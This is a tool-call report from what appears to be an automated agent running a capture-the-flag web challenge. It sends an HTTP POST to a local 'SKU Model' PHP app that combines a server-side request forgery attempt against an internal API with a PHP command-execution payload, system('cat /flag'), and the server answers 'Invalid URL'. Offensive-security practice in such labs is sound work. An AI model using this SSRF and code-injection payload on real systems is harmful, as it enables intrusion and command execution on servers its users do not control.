# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-5
- **Identifier**: internal_api_process_multipart
- **Call ID**: 3EeXJyHi2Uej8svdL399QJGiwNf

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process&file=%3C%3Fphp%20system%28%27cat%20%2Fflag%27%29%3B%20%3F%3E
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_url.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_url.php)
[info] request packet (395 bytes):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 144

url=http%253A%252F%252F127.0.0.1%253A4455%252Fsku_process&file=%253C%253Fphp%2520system%2528%2527cat%2520%252Fflag%2527%2529%253B%2520%253F%253E
[info] remote 127.0.0.1:8081 is open
[info] dns: 147ns, connect: 203.827µs, server: 25.221699ms, total: 26.211019ms
[info] response: HTTP/1.1 200 OK (body size: 588)
[info] request packet [size:395] saved to /home/djx/yakit-projects/temp/http-request-3540470689.txt
[info] response packet [size:786] saved to /home/djx/yakit-projects/temp/http-response-1255782704.txt
[info] response packet (786 bytes):
HTTP/1.1 200 OK
Date: Thu, 04 Jun 2026 02:25:40 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 588

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.18.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Invalid URL
        </div>
    

</body>
</html>

``````````

## STDERR

(empty)
